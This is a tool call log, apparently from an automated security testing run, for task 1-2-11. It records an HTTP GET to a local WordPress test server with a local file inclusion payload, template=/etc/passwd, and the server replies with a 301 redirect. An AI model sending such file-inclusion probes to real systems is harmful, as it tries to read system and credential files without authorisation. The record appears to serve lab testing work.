# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-11
- **Identifier**: lfi_param_template_test
- **Call ID**: 3EskYi4NIMQShtaCKRvtApPobBY

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: template=/etc/passwd
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32905/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32905/)
[info] request packet (195 bytes):
GET /?template=%2Fetc%2Fpasswd HTTP/1.1
Host: 127.0.0.1:32905
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32905 is open
[info] dns: 99ns, connect: 412.201µs, server: 52.997307ms, total: 54.185628ms
[info] response: HTTP/1.1 301 Moved Permanently (body size: 0)
[info] request packet [size:195] saved to /home/djx/yakit-projects/temp/http-request-1912962957.txt
[info] response packet [size:268] saved to /home/djx/yakit-projects/temp/http-response-1887218735.txt
[info] response packet (268 bytes):
HTTP/1.1 301 Moved Permanently
Date: Tue, 09 Jun 2026 03:11:53 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
X-Redirect-By: WordPress
Location: http://127.0.0.1/?template=%2Fetc%2Fpasswd
Content-Type: text/html; charset=UTF-8
Content-Length: 0


``````````

## STDERR

(empty)
